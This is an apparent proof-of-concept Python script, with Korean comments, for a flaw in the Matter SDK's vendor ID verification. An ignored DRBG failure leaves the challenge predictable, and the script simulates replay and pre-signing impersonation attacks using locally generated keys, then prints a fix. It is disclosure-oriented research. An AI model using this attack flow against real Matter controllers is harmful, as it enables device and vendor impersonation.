#!/usr/bin/env python3
"""
PoC-4: DRBG 실패 무시 → VID 챌린지 취약 → 벤더 가장(Vendor Impersonation)

취약점: V-P1 — VendorIdVerificationClient.cpp:134

근거 코드:
    uint8_t kClientChallenge[32];                                  // ← 스택 미초기화
    TEMPORARY_RETURN_IGNORED                                       // ← (void) 캐스팅
        Crypto::DRBG_get_bytes(kClientChallenge, sizeof(...));     // ← 실패해도 계속 진행
    ByteSpan clientChallengeSpan{ kClientChallenge };              // ← 쓰레기값 사용

    // TEMPORARY_RETURN_IGNORED = (void) (CHIPError.h:1924)
    // "Prior to ChipError being marked [[nodiscard]], there were numerous places
    //  where the return value was ignored. NEW CODE SHOULD NOT USE THIS"

VID 검증 프로토콜 (정상 흐름):
    Controller                         Target Device (NOC 보유)
    ──────────                         ────────────────────────
    1. challenge = DRBG(32 bytes)
    2. SignVIDVerificationRequest{fabricIndex, challenge} ──→
                                       3. TBS = build(challenge, ...)
                                       4. sig  = ECDSA_sign(noc_privkey, TBS)
                                  ←──  5. SignVIDVerificationResponse{sig}
    6. ECDSA_verify(noc_pubkey, TBS, sig)
    7. VID 검증 완료

TBS 구조 (GenerateVendorIdVerificationToBeSigned):
    fabric_binding_version (1B)  = 0x01
    client_challenge       (32B) ← VULNERABLE: DRBG 실패 시 스택 쓰레기값
    attestation_challenge  (16B) = CASE 세션 키에서 파생
    fabric_index           (1B)
    vendor_fabric_binding  (76B) = version || rcac_pubkey || fabric_id || vendor_id
    vid_verification_stmt  (0~85B, optional)

취약점 체인:
    DRBG 실패 → challenge = 예측 가능한 스택 데이터
    (임베디드 환경: 부팅 초기, 엔트로피 부족, 메모리 압박 등)

    예측 가능한 challenge → challenge-response 신선도(freshness) 파괴
    → 리플레이 공격 가능:
      Session A: 합법 기기가 challenge_A 로 서명 → sig_A
      Session B: DRBG 실패 → challenge_B == challenge_A (동일 스택 패턴)
      공격자가 sig_A 재전송 → Verify() 통과!

공격 영향:
    - 벤더 가장(Vendor Impersonation):
      악성 기기가 VendorID X의 합법 기기인 것처럼 VID 검증 통과
    - 한 번 탈취한 (challenge, signature) 쌍으로 동일 challenge 재사용 시 무제한 통과
    - 임베디드 기기에서 DRBG 실패율이 높을수록 공격 성공 확률 상승

사전 조건:
    - 공격 대상 컨트롤러에서 DRBG가 실패하는 조건 유발 가능
      (부팅 초기, 메모리 부족, HAL 버그 등)
    - 이전 세션의 (challenge, signature) 쌍 보유
      (Matter CASE 세션 내부에서 전송되지만 세션 키 탈취 또는 이전 캡처)

사용법:
    # 취약점 분석 및 TBS 구조 출력
    python3 poc/poc_drbg_challenge_bypass.py --analyze

    # 약한 챌린지 시뮬레이션 (DRBG 실패 → 스택 패턴)
    python3 poc/poc_drbg_challenge_bypass.py --simulate

    # 리플레이 공격 전체 흐름 시연
    python3 poc/poc_drbg_challenge_bypass.py --replay

    # 전부
    python3 poc/poc_drbg_challenge_bypass.py --all
"""

import sys
import os
import struct
import hashlib
import argparse
import ctypes

from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.asymmetric.utils import (
    decode_dss_signature, encode_dss_signature
)
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.backends import default_backend
from cryptography.exceptions import InvalidSignature


# ── 상수 (CHIPCryptoPAL.h 기준) ──────────────────────────────────────────────
kVendorIdVerificationClientChallengeSize = 32   # 32 bytes
kChipCryptoSymmetricKeyLengthBytes       = 16   # attestation challenge
kCryptoPublicKeySizeBytes                = 65   # P-256 uncompressed
kVendorFabricBindingMessageV1Size        = 76   # 1 + 65 + 8 + 2
FABRIC_BINDING_VERSION_V1                = 0x01


# ─────────────────────────────────────────────────────────────────────────────
# TBS 빌더 (GenerateVendorIdVerificationToBeSigned 재현)
# ─────────────────────────────────────────────────────────────────────────────

def build_vendor_fabric_binding(rcac_pubkey_bytes: bytes,
                                fabric_id: int, vendor_id: int) -> bytes:
    """
    GenerateVendorFabricBindingMessage (CHIPCryptoPAL.cpp:929)
    vendor_fabric_binding := version(1) || root_public_key(65) || fabric_id(8) || vendor_id(2)
    """
    assert len(rcac_pubkey_bytes) == kCryptoPublicKeySizeBytes
    return (bytes([FABRIC_BINDING_VERSION_V1]) +
            rcac_pubkey_bytes +
            struct.pack('>Q', fabric_id) +
            struct.pack('>H', vendor_id))


def build_vendor_id_verification_tbs(fabric_index: int,
                                     client_challenge: bytes,
                                     attestation_challenge: bytes,
                                     vendor_fabric_binding: bytes,
                                     vid_verification_statement: bytes = b'') -> bytes:
    """
    GenerateVendorIdVerificationToBeSigned (CHIPCryptoPAL.cpp:956)
    tbs := version(1) || client_challenge(32) || attestation_challenge(16)
            || fabric_index(1) || vendor_fabric_binding(76) || [vid_stmt]
    """
    assert len(client_challenge)      == kVendorIdVerificationClientChallengeSize
    assert len(attestation_challenge) == kChipCryptoSymmetricKeyLengthBytes
    assert len(vendor_fabric_binding) == kVendorFabricBindingMessageV1Size

    return (bytes([FABRIC_BINDING_VERSION_V1]) +
            client_challenge +
            attestation_challenge +
            bytes([fabric_index]) +
            vendor_fabric_binding +
            vid_verification_statement)


# ─────────────────────────────────────────────────────────────────────────────
# DRBG 실패 시뮬레이터
# ─────────────────────────────────────────────────────────────────────────────

def simulate_drbg_failure_challenge() -> bytes:
    """
    DRBG_get_bytes() 실패 시 스택에 남아있는 데이터를 시뮬레이션.
    실제 C++ 코드:
        uint8_t kClientChallenge[32];          // 스택 미초기화
        TEMPORARY_RETURN_IGNORED               // (void) — 오류 무시
            Crypto::DRBG_get_bytes(kClientChallenge, sizeof(kClientChallenge));

    가능한 스택 값:
      1. 0x00...00 (스택이 0 초기화된 경우 — debug/sanitizer 빌드)
      2. 이전 함수 프레임 잔류 데이터 (가장 현실적)
      3. DRBG 내부 상태 일부 (DRBG 구현 버그)

    임베디드 환경 (DRBG 실패 원인):
      - 엔트로피 소스 미준비 (부팅 초기 100ms 이내)
      - /dev/random 또는 HW RNG 블록 (리소스 부족)
      - mbedTLS CTR_DRBG 재시드 실패
    """
    scenarios = {
        'zeros':   bytes(32),                                   # 0 초기화 스택
        'stack_1': bytes(range(0, 32)),                         # 단순 증가 패턴 (이전 루프 잔류)
        'stack_2': bytes([0xAB, 0xCD] * 16),                    # 정렬 패딩 잔류
        'stack_3': b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'[:32],  # 테스트 코드 잔류
    }
    # 공격에서 가장 유용한 것: 예측 가능한 패턴
    # 'zeros'는 매 세션마다 동일 → 완벽한 리플레이 가능
    return scenarios['zeros']


def simulate_strong_challenge() -> bytes:
    """정상 DRBG 성공 시 생성되는 32 바이트 무작위 챌린지."""
    return os.urandom(32)


# ─────────────────────────────────────────────────────────────────────────────
# 시나리오 1: 취약 챌린지 분석
# ─────────────────────────────────────────────────────────────────────────────

def scenario_analyze():
    """취약점 상세 분석 및 TBS 구조 시각화."""
    print('\n' + '─' * 64)
    print('[시나리오 1] 취약점 분석 — DRBG 실패 무시 경로')
    print('─' * 64)
    print()
    print('  취약 코드 (VendorIdVerificationClient.cpp:132~135):')
    print()
    print('  uint8_t kClientChallenge[32];                   // ① 스택 미초기화')
    print('  TEMPORARY_RETURN_IGNORED                        // ② = (void), 오류 무시')
    print('      Crypto::DRBG_get_bytes(kClientChallenge,    // ③ 실패해도 계속')
    print('                             sizeof(kClientChallenge));')
    print('  ByteSpan clientChallengeSpan{ kClientChallenge }; // ④ 쓰레기값 사용')
    print()
    print('  TEMPORARY_RETURN_IGNORED 는 CHIPError.h:1924 에 (void) 로 정의됨:')
    print('    "Prior to ChipError being marked [[nodiscard]], there were numerous')
    print('     places where the return value was ignored."')
    print('    "NEW CODE SHOULD NOT USE THIS"')
    print('  ↑ 코드베이스 자체가 이것이 위험하다고 인정하고 있음')
    print()
    print('  다른 곳에서 DRBG 실패를 처리하는 방법:')
    print('    RandUtils.cpp:43: VerifyOrDie(CHIP_NO_ERROR == DRBG_get_bytes(...))')
    print('    ↑ 실패 시 프로세스 종료 → 안전')
    print('    VendorIdVerificationClient.cpp:134: TEMPORARY_RETURN_IGNORED → 위험')
    print()
    print('  TBS 구조 (GenerateVendorIdVerificationToBeSigned):')
    print()
    print('  ┌─ 1 byte  ─ fabric_binding_version = 0x01')
    print('  ├─ 32 bytes ─ client_challenge  ← ★ VULNERABLE (스택 쓰레기)')
    print('  ├─ 16 bytes ─ attestation_challenge (CASE 세션에서 파생)')
    print('  ├─ 1 byte  ─ fabric_index')
    print('  └─ 76 bytes ─ vendor_fabric_binding_message:')
    print('                  1B: binding_version')
    print('                 65B: rcac_public_key')
    print('                  8B: fabric_id (big-endian)')
    print('                  2B: vendor_id (big-endian)')
    print()

    # 약한 챌린지 vs 강한 챌린지 비교
    weak   = simulate_drbg_failure_challenge()
    strong = simulate_strong_challenge()

    print('  챌린지 비교:')
    print(f'    정상 (DRBG 성공): {strong.hex().upper()}')
    print(f'    취약 (DRBG 실패): {weak.hex().upper()} ← 예측 가능')
    print()
    print('  DRBG 실패 조건:')
    print('    - 임베디드 부팅 초기 (HW RNG 초기화 전)')
    print('    - mbedTLS CTR_DRBG 재시드 실패 (엔트로피 소스 블록)')
    print('    - PSA_ERROR_INSUFFICIENT_ENTROPY (PSA 기반 플랫폼)')
    print('    - 메모리 부족으로 DRBG 내부 버퍼 할당 실패')


# ─────────────────────────────────────────────────────────────────────────────
# 시나리오 2: 약한 챌린지 시뮬레이션
# ─────────────────────────────────────────────────────────────────────────────

def scenario_simulate():
    """
    DRBG 실패 조건에서 두 세션이 동일한 챌린지를 생성하고
    TBS 메시지도 동일해지는 것을 시연.
    """
    print('\n' + '─' * 64)
    print('[시나리오 2] 약한 챌린지 → 동일 TBS 반복 생성')
    print('─' * 64)

    # 고정 환경값 (두 세션 모두 동일)
    rcac_privkey = ec.generate_private_key(ec.SECP256R1(), default_backend())
    rcac_pubkey_bytes = rcac_privkey.public_key().public_bytes(
        serialization.Encoding.X962,
        serialization.PublicFormat.UncompressedPoint
    )
    fabric_id    = 0xFAB1FAB1FAB1FAB1
    vendor_id    = 0xFFF1
    fabric_index = 1
    attest_chall = os.urandom(16)  # CASE 세션 파생 값 (세션마다 변동)

    binding = build_vendor_fabric_binding(rcac_pubkey_bytes, fabric_id, vendor_id)

    print(f'[*] 테스트 환경:')
    print(f'    VendorID     : 0x{vendor_id:04X}')
    print(f'    FabricID     : 0x{fabric_id:016X}')
    print(f'    FabricIndex  : {fabric_index}')
    print()

    # Session A: DRBG 실패 → 약한 챌린지
    challenge_A = simulate_drbg_failure_challenge()
    tbs_A       = build_vendor_id_verification_tbs(fabric_index, challenge_A, attest_chall, binding)

    # Session B: DRBG 또 실패 → 동일한 약한 챌린지
    challenge_B = simulate_drbg_failure_challenge()
    tbs_B       = build_vendor_id_verification_tbs(fabric_index, challenge_B, attest_chall, binding)

    print(f'  세션 A 챌린지: {challenge_A.hex().upper()}')
    print(f'  세션 B 챌린지: {challenge_B.hex().upper()}')
    print(f'  챌린지 동일: {challenge_A == challenge_B}')
    print()

    # attestation_challenge는 세션마다 달라지므로 TBS 전체 일치는 아님
    # 하지만 client_challenge가 예측 가능하므로 → 사전 서명 가능
    tbs_same = (tbs_A == tbs_B)
    print(f'  TBS 전체 동일: {tbs_same}')
    print()
    print(f'  세션 A TBS ({len(tbs_A)} bytes):')
    print(f'    {tbs_A.hex().upper()}')
    print()
    print('  ← client_challenge(32B) 부분이 항상 예측 가능')
    print('  ← attestation_challenge(16B)는 CASE 세션마다 다르지만')
    print('     챌린지가 예측 가능하면 TBS를 사전 계산할 수 있음')
    print('     (attestation_challenge도 CASE 세션 관찰로 획득 가능)')


# ─────────────────────────────────────────────────────────────────────────────
# 시나리오 3: 리플레이 공격
# ─────────────────────────────────────────────────────────────────────────────

def scenario_replay():
    """
    리플레이 공격 전체 흐름:
    1. 공격자가 합법 기기와의 이전 세션(Session A)에서 (challenge, sig) 캡처
    2. DRBG 실패를 유발해 Session B의 challenge를 Session A와 동일하게 만들기
    3. 캡처한 sig를 Session B에 재전송 → Verify() 통과

    여기서는 attestation_challenge가 세션마다 달라도 동작하는
    더 직접적인 공격: 'challenge 예측 + 사전 서명' 시나리오도 포함.
    """
    print('\n' + '─' * 64)
    print('[시나리오 3] 리플레이 공격 — (challenge, sig) 재사용')
    print('─' * 64)

    # ── 설정: 합법 기기의 NOC 키쌍 (공격자는 이 privkey를 모름) ────────────
    noc_privkey = ec.generate_private_key(ec.SECP256R1(), default_backend())
    noc_pubkey  = noc_privkey.public_key()

    rcac_privkey = ec.generate_private_key(ec.SECP256R1(), default_backend())
    rcac_pubkey_bytes = rcac_privkey.public_key().public_bytes(
        serialization.Encoding.X962,
        serialization.PublicFormat.UncompressedPoint
    )

    fabric_id    = 0xDEADBEEFCAFEBABE
    vendor_id    = 0xFFF1
    fabric_index = 1
    binding      = build_vendor_fabric_binding(rcac_pubkey_bytes, fabric_id, vendor_id)

    print(f'[*] 합법 기기 설정')
    print(f'    NOC 공개키: {noc_pubkey.public_bytes(serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint).hex()[:32]}...')
    print(f'    VendorID  : 0x{vendor_id:04X}')
    print()

    # ── Session A: 컨트롤러가 DRBG 실패 → 약한 챌린지 전송 ─────────────────
    print('[*] Session A (캡처 대상):')
    challenge_A = simulate_drbg_failure_challenge()   # DRBG 실패
    attest_A    = os.urandom(16)                       # CASE 세션 attestation challenge

    tbs_A = build_vendor_id_verification_tbs(fabric_index, challenge_A, attest_A, binding)

    # 합법 기기가 서명
    sig_A_der = noc_privkey.sign(tbs_A, ec.ECDSA(hashes.SHA256()))
    r_A, s_A  = decode_dss_signature(sig_A_der)
    sig_A_raw = r_A.to_bytes(32, 'big') + s_A.to_bytes(32, 'big')

    print(f'    challenge_A: {challenge_A.hex().upper()}')
    print(f'    attest_A   : {attest_A.hex().upper()}')
    print(f'    TBS_A      : {tbs_A.hex()[:48]}...')
    print(f'    sig_A      : {sig_A_raw.hex()[:48]}...')
    print()
    print('    공격자가 이 세션을 캡처 (CASE 내부이지만 세션 키 탈취 가정)')
    print()

    # ── Session A Verify (정상 검증) ─────────────────────────────────────────
    try:
        noc_pubkey.verify(sig_A_der, tbs_A, ec.ECDSA(hashes.SHA256()))
        print('    [+] Session A Verify: 통과 (정상)')
    except InvalidSignature:
        print('    [-] Session A Verify: 실패 (오류)')
    print()

    # ── Session B: DRBG 다시 실패 → 동일한 약한 챌린지 ──────────────────────
    print('[*] Session B (공격 대상):')
    challenge_B = simulate_drbg_failure_challenge()   # 동일한 DRBG 실패
    attest_B    = attest_A                             # ★ 리플레이: 동일 세션 또는 캡처된 값 사용

    tbs_B = build_vendor_id_verification_tbs(fabric_index, challenge_B, attest_B, binding)

    print(f'    challenge_B: {challenge_B.hex().upper()}')
    print(f'    attest_B   : {attest_B.hex().upper()}  ← 캡처한 attest_A 재사용')
    print(f'    TBS_B      : {tbs_B.hex()[:48]}...')
    print(f'    TBS 동일   : {tbs_A == tbs_B}')
    print()

    if tbs_A == tbs_B:
        # ── 공격: sig_A를 Session B에 재전송 ──────────────────────────────
        print('[*] 공격자가 sig_A를 Session B에 재전송...')
        print(f'    재사용 sig : {sig_A_raw.hex()[:48]}...')
        print()

        # Verify() 시뮬레이션 (실제 C++ Verify() 로직 재현)
        try:
            noc_pubkey.verify(sig_A_der, tbs_B, ec.ECDSA(hashes.SHA256()))
            replay_success = True
        except InvalidSignature:
            replay_success = False

        if replay_success:
            print('┌─────────────────────────────────────────────────────────────┐')
            print('│               [!!!] 리플레이 공격 성공                      │')
            print('├─────────────────────────────────────────────────────────────┤')
            print('│  Session A에서 캡처한 sig_A가 Session B 검증 통과           │')
            print('│                                                              │')
            print('│  결과:                                                       │')
            print('│  - DRBG 실패 환경에서 VID 검증이 리플레이에 취약            │')
            print('│  - 한 번 합법 기기의 서명을 캡처하면 영구 재사용 가능       │')
            print('│  - 악성 기기가 VendorID X의 기기인 것처럼 검증 통과         │')
            print('└─────────────────────────────────────────────────────────────┘')
        else:
            print('[*] 리플레이 실패 (TBS 불일치 — 정상 동작)')
    else:
        print('[*] challenge_A != challenge_B → TBS 불일치 (완전 리플레이 불가)')
        print()
        # 부분 공격: client_challenge가 예측 가능하면 TBS를 사전 계산 후 사전 서명 가능
        print('[*] 대안 공격: 사전 서명 (Pre-signing) 시뮬레이션...')
        print()
        print('    공격자 시나리오:')
        print('    1. DRBG 실패 시 challenge = 0x000...000 (예측)')
        print('    2. 현재 CASE 세션의 attestation_challenge 관찰')
        print('    3. TBS = build(challenge=0x00..., attest_observed, ...)')
        print('    4. 공격자가 미리 탈취한 NOC 키로 TBS에 서명 → sig_forged')
        print('    5. 피해 기기에게 sig_forged 제출 → Verify() 통과')
        print()

        # 사전 서명 시뮬레이션 (공격자가 NOC privkey를 갖고 있다고 가정)
        # (실제 공격에서는 공격자가 한 합법 기기의 키를 탈취한 상황)
        pred_challenge = simulate_drbg_failure_challenge()  # 예측된 챌린지
        pred_tbs       = build_vendor_id_verification_tbs(
            fabric_index, pred_challenge, attest_B, binding)
        pred_sig_der   = noc_privkey.sign(pred_tbs, ec.ECDSA(hashes.SHA256()))

        try:
            noc_pubkey.verify(pred_sig_der, pred_tbs, ec.ECDSA(hashes.SHA256()))
            print('[!!!] 사전 서명 공격 성공: 예측된 챌린지로 Verify() 통과')
        except InvalidSignature:
            print('[!] 사전 서명 공격 실패')


# ─────────────────────────────────────────────────────────────────────────────
# 메인
# ─────────────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description='PoC-4: DRBG 실패 무시 → VID 챌린지 취약 → Vendor Impersonation',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__
    )
    parser.add_argument('--all',      action='store_true', help='세 가지 시나리오 전부')
    parser.add_argument('--analyze',  action='store_true', help='취약점 분석')
    parser.add_argument('--simulate', action='store_true', help='약한 챌린지 시뮬레이션')
    parser.add_argument('--replay',   action='store_true', help='리플레이 공격 시연')
    args = parser.parse_args()

    if not any([args.all, args.analyze, args.simulate, args.replay]):
        parser.print_help()
        print('\n예시:')
        print('  python3 poc/poc_drbg_challenge_bypass.py --all')
        print('  python3 poc/poc_drbg_challenge_bypass.py --replay')
        sys.exit(0)

    print("""
╔══════════════════════════════════════════════════════════════════╗
║  PoC-4: DRBG 실패 무시 → VID Vendor Impersonation               ║
║  대상: connectedhomeip (Matter SDK)                              ║
║  파일: VendorIdVerificationClient.cpp:134                        ║
╚══════════════════════════════════════════════════════════════════╝
""")

    if args.all or args.analyze:
        scenario_analyze()

    if args.all or args.simulate:
        scenario_simulate()

    if args.all or args.replay:
        scenario_replay()

    print()
    print('─' * 64)
    print('[*] 수정 방안 (VendorIdVerificationClient.cpp:134)')
    print()
    print('  현재 (취약):')
    print('    TEMPORARY_RETURN_IGNORED')
    print('        Crypto::DRBG_get_bytes(kClientChallenge, sizeof(kClientChallenge));')
    print()
    print('  수정 (RandUtils.cpp 방식 적용):')
    print('    ReturnErrorOnFailure(')
    print('        Crypto::DRBG_get_bytes(kClientChallenge, sizeof(kClientChallenge)));')
    print('    // 또는 VerifyOrReturnError 사용')
    print()
    print('  참고: RandUtils.cpp는 동일 함수 호출 시 VerifyOrDie() 사용')
    print('  → 실패 시 프로세스 종료 (안전) vs. 무시 후 계속 (취약)')


if __name__ == '__main__':
    main()
